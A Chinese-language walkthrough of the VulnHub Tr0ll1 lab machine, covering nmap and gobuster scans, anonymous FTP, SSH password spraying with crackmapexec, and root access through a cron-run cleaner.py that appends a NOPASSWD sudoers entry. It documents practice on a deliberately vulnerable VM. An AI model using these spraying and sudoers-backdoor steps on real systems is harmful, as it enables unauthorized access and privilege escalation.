---
date: 2023-08-10T18:13:17+08:00
title : 'VulnHub-tr0ll1'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
# Nmap 7.94 scan initiated Thu Aug 10 10:23:43 2023 as: nmap -sT -p- --min-rate 10000 -o reports/nmap-tcp 10.1.1.135
Nmap scan report for 10.1.1.135
Host is up (0.0020s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
MAC Address: 00:0C:29:39:E9:62 (VMware)

# Nmap 7.94 scan initiated Thu Aug 10 10:24:42 2023 as: nmap -sU --top-ports 20 -o reports/nmap-udp 10.1.1.135
Nmap scan report for 10.1.1.135
Host is up (0.00050s latency).

PORT      STATE         SERVICE
53/udp    open|filtered domain
67/udp    closed        dhcps
68/udp    open|filtered dhcpc
69/udp    open|filtered tftp
123/udp   closed        ntp
135/udp   open|filtered msrpc
137/udp   open|filtered netbios-ns
138/udp   closed        netbios-dgm
139/udp   closed        netbios-ssn
161/udp   closed        snmp
162/udp   closed        snmptrap
445/udp   closed        microsoft-ds
500/udp   closed        isakmp
514/udp   open|filtered syslog
520/udp   closed        route
631/udp   closed        ipp
1434/udp  open|filtered ms-sql-m
1900/udp  closed        upnp
4500/udp  closed        nat-t-ike
49152/udp closed        unknown
MAC Address: 00:0C:29:39:E9:62 (VMware)

# Nmap 7.94 scan initiated Thu Aug 10 10:24:28 2023 as: nmap -sT -sC -sV -O -A -p22,21,80 -o nmap-details.txt 10.1.1.135
Nmap scan report for 10.1.1.135
Host is up (0.00048s latency).

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.2
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to 10.1.1.129
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 600
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 1
|      vsFTPd 3.0.2 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rwxrwxrwx    1 1000     0            8068 Aug 10  2014 lol.pcap [NSE: writeable]
22/tcp open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   1024 d6:18:d9:ef:75:d3:1c:29:be:14:b5:2b:18:54:a9:c0 (DSA)
|   2048 ee:8c:64:87:44:39:53:8c:24:fe:9d:39:a9:ad:ea:db (RSA)
|   256 0e:66:e6:50:cf:56:3b:9c:67:8b:5f:56:ca:ae:6b:f4 (ECDSA)
|_  256 b2:8b:e2:46:5c:ef:fd:dc:72:f7:10:7e:04:5f:25:85 (ED25519)
80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.7 (Ubuntu)
| http-robots.txt: 1 disallowed entry
|_/secret
MAC Address: 00:0C:29:39:E9:62 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.9
Network Distance: 1 hop
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE
HOP RTT     ADDRESS
1   0.48 ms 10.1.1.135

# Nmap 7.94 scan initiated Thu Aug 10 10:25:05 2023 as: nmap --script=vuln -sV -p22,80, -o reports/nmap-vuln.txt 10.1.1.135
Nmap scan report for 10.1.1.135
Host is up (0.00054s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
|_http-server-header: Apache/2.4.7 (Ubuntu)
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-csrf: Couldn't find any CSRF vulnerabilities.
| http-enum:
|   /robots.txt: Robots file
|_  /secret/: Potentially interesting folder
| http-slowloris-check:
|   VULNERABLE:
|   Slowloris DOS attack
|     State: LIKELY VULNERABLE
|     IDs:  CVE:CVE-2007-6750
|       Slowloris tries to keep many connections to the target web server open and hold
|       them open as long as possible.  It accomplishes this by opening connections to
|       the target web server and sending a partial request. By doing so, it starves
|       the http server's resources causing Denial Of Service.
|
|     Disclosure date: 2009-09-17
|     References:
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2007-6750
|_      http://ha.ckers.org/slowloris/
MAC Address: 00:0C:29:39:E9:62 (VMware)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ gobuster dir -u http://10.1.1.135 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,txt,php,zip
/index.html           (Status: 200) [Size: 36]
/.html                (Status: 403) [Size: 282]
/robots.txt           (Status: 200) [Size: 31]
/secret               (Status: 301) [Size: 308] [--> http://10.1.1.135/secret/]
/server-status        (Status: 403) [Size: 290]
```

这里ftp匿名登录binary获得lol.pcap，基本套路没什么可说的

```text
$ strings lol.pcap
Linux 3.12-kali1-486
Dumpcap 1.10.2 (SVN Rev 51934 from /trunk-1.10)
eth0
host 10.0.0.6
Linux 3.12-kali1-486
220 (vsFTPd 3.0.2)
"USER anonymous
331 Please specify the password.
PASS password
230 Login successful.
SYST
215 UNIX Type: L8
PORT 10,0,0,12,173,198
200 PORT command successful. Consider using PASV.
LIST
150 Here comes the directory listing.
-rw-r--r--    1 0        0             147 Aug 10 00:38 secret_stuff.txt
226 Directory send OK.
TYPE I
W200 Switching to Binary mode.
PORT 10,0,0,12,202,172
g>      @
W200 PORT command successful. Consider using PASV.
RETR secret_stuff.txt
W150 Opening BINARY mode data connection for secret_stuff.txt (147 bytes).
WWell, well, well, aren't you just a clever little devil, you almost found the sup3rs3cr3tdirlol :-P
Sucks, you were so close... gotta TRY HARDER!
W226 Transfer complete.
TYPE A
O200 Switching to ASCII mode.
{PORT 10,0,0,12,172,74
O200 PORT command successful. Consider using PASV.
{LIST
O150 Here comes the directory listing.
O-rw-r--r--    1 0        0             147 Aug 10 00:38 secret_stuff.txt
O226 Directory send OK.
{QUIT
221 Goodbye.
Counters provided by dumpcap
```

我首先是考虑的这是一个密码，所以根据获得的信息建立的一个user.dir和pass.dir，但是根本行不通的，且此时发现这个靶机对于22端口的爆破是有防护的。

失败后尝试的构建文件名从tftp上下载文件

还是失败！

然后

我突然发现这个字符串有奥秘啊！

```text
supersecret dir lol
```

直接访问http://10.1.1.135/sup3rs3cr3tdirlol

发现是有这个目录的!!!

```text
$ wget http://10.1.1.135/sup3rs3cr3tdirlol/roflmao
```

查看文件类型

```text
$ file roflmao
roflmao: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.24, BuildID[sha1]=5e14420eaa59e599c2f508490483d959f3d2cf4f, not stripped
```

检查捆绑信息

```text
$ binwalk roflmao

DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             ELF, 32-bit LSB executable, Intel 80386, version 1 (SYSV)
```

放进IDA里读一读

发现

```text
mov     dword ptr [esp], offset aFindAddress0x0 ; "Find address 0x0856BF to proceed"
```

但是我们没有在程序中找到0x0856BF内存地址

（其实这里不需要找，因为就没有3位的hex地址......）

想到这个靶机给我的感觉，我将ssh和加web目录都尝试了一下

发现可以访问 http://10.1.1.135/0x0856BF/

发现是有这个web目录的

下载文件

```text
$ crackmapexec ssh 10.1.1.135 -u which_one_lol.txt -p Pass.txt --continue-on-success
SSH         10.1.1.135      22     10.1.1.135       [*] SSH-2.0-OpenSSH_6.6.1p1 Ubuntu-2ubuntu2
SSH         10.1.1.135      22     10.1.1.135       [-] maleus:Good_job_:) Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] ps-aux:Good_job_:) Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] felux:Good_job_:) Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] Eagle11:Good_job_:) Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] genphlux:Good_job_:) Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] usmc8892:Good_job_:) Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] blawrg:Good_job_:) Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] wytshadow:Good_job_:) [Errno None] Unable to connect to port 22 on 10.1.1.135
SSH         10.1.1.135      22     10.1.1.135       [-] vis1t0r:Good_job_:) [Errno None] Unable to connect to port 22 on 10.1.1.135
SSH         10.1.1.135      22     10.1.1.135       [-] overflow:Good_job_:) [Errno None] Unable to connect to port 22 on 10.1.1.135
```

这里有防止爆破的机制，剩下的手工试了一下，发现还是不行

这里卡了很久，因为没有任何信息

仔细观察第二个文件的名字

```text
this folder contains the password ！
```

打开这个文件是什么

```text
Pass.txt
```

直接跑ssh！

```text
$ crackmapexec ssh 10.1.1.135 -u which_one_lol.txt -p pass --continue-on-success
SSH         10.1.1.135      22     10.1.1.135       [*] SSH-2.0-OpenSSH_6.6.1p1 Ubuntu-2ubuntu2
SSH         10.1.1.135      22     10.1.1.135       [-] wytshadow:Pass.txt Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] vis1t0r:Pass.txt Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [+] overflow:Pass.txt
SSH         10.1.1.135      22     10.1.1.135       [-] maleus:Pass.txt Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] ps-aux:Pass.txt Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] felux:Pass.txt Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] Eagle11:Pass.txt Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] genphlux:Pass.txt Authentication failed.
SSH         10.1.1.135      22     10.1.1.135       [-] usmc8892:Pass.txt [Errno None] Unable to connect to port 22 on 10.1.1.135
SSH         10.1.1.135      22     10.1.1.135       [-] blawrg:Pass.txt [Errno None] Unable to connect to port 22 on 10.1.1.135
```

见证奇迹的时刻到了！！！

获得凭据：overflow:Pass.txt

```text
$ ssh overflow@10.1.1.135
overflow@10.1.1.135's password: Pass.txt
Welcome to Ubuntu 14.04.1 LTS (GNU/Linux 3.13.0-32-generic i686)

 * Documentation:  https://help.ubuntu.com/

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.


The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

Last login: Wed Aug 13 01:14:09 2014 from 10.0.0.12
Could not chdir to home directory /home/overflow: No such file or directory
$ id
uid=1002(overflow) gid=1002(overflow) groups=1002(overflow)
```

然后玩着玩着就

```text
Broadcast Message from root@trol
        (somewhere) at 4:20 ...

TIMES UP LOL!
```

自动任务提权！！！

```text
$ cat /etc/crontab
cat: /etc/crontab: Permission denied

overflow@troll:/var/log$ find / -name cron* 2>/dev/null
/var/log/cronlog

$ find / -name cron* 2>/dev/null
/usr/sbin/cron
/usr/share/vim/vim74/syntax/crontab.vim
/usr/share/man/man1/crontab.1.gz
/usr/share/man/man8/cron.8.gz
/usr/share/man/man5/crontab.5.gz
/usr/share/doc/cron
/usr/share/doc/cron/examples/cron-stats.pl
/usr/share/doc/cron/examples/crontab2english.pl
/usr/share/doc/cron/examples/cron-tasks-review.sh
/usr/share/bug/cron
/usr/share/bash-completion/completions/crontab
/usr/bin/crontab
/run/crond.reboot
/run/crond.pid
/etc/init.d/cron
/etc/cron.d
/etc/cron.hourly
/etc/cron.monthly
/etc/cron.daily
/etc/init/cron.conf
/etc/default/cron
/etc/crontab
/etc/pam.d/cron
/etc/cron.weekly
/var/spool/cron
/var/spool/cron/crontabs
/var/log/cronlog
/var/lib/dpkg/info/cron.conffiles
/var/lib/dpkg/info/cron.preinst
/var/lib/dpkg/info/cron.prerm
/var/lib/dpkg/info/cron.postinst
/var/lib/dpkg/info/cron.postrm
/var/lib/dpkg/info/cron.list
/var/lib/dpkg/info/cron.md5sums

$ cat /var/log/cronlog
*/2 * * * * cleaner.py

$ find / -name cleaner.py 2>/dev/null
/lib/log/cleaner.py
```

这里记得$ bash起一个bash，否则vim会很难受

你要是烦那个 .viminfo 就设置 HOME=/tmp

```text
$ cat /lib/log/cleaner.py
#!/usr/bin/env python
import os
import sys
try:
        os.system('echo "overflow ALL=(ALL)NOPASSWD: ALL" >> /etc/sudoers ')
except:
        sys.exit()

overflow@troll:/$ sudo -l
sudo: unable to resolve host troll
Matching Defaults entries for overflow on troll:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User overflow may run the following commands on troll:
    (ALL) NOPASSWD: ALL

$ sudo bash
sudo: unable to resolve host troll
root@troll:/root# id
uid=0(root) gid=0(root) groups=0(root)
root@troll:/root# cat
.bash_history     proof.txt         .selected_editor  .ssh/             .viminfo

root@troll:/root# cat proof.txt
Good job, you did it!


702a8c18d29c6f3ca0d99ef5712bfbdc
```
